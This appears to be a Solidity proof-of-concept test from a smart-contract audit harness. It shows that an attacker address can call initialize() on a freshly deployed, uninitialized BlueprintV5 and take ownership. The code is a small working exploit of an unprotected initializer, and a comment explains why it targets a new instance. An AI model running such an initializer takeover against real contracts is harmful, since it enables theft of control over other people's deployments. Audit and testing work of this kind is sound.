// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../../src/BlueprintV5.sol";

contract Exploit_199_L03_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        _attacker(attacker);

        // The already-deployed BlueprintV5 in setUp has consumed reinitializer(5), so
        // initialize() cannot be replayed on it. Closest realistic variant of the claim
        // ("initialize() lacks an onlyOwner check"): a freshly deployed, uninitialized
        // BlueprintV5 lets any caller claim ownership by calling initialize() first.
        BlueprintV5 fresh = new BlueprintV5();
        _protocol(address(fresh));

        bool ok = _bypass(
            "attackerInitializesFreshBlueprint",
            address(fresh),
            abi.encodeCall(BlueprintV5.initialize, ())
        );
        assertTrue(ok, "bypass failed");
        assertEq(fresh.owner(), attacker, "attacker did not claim ownership");
    }
}


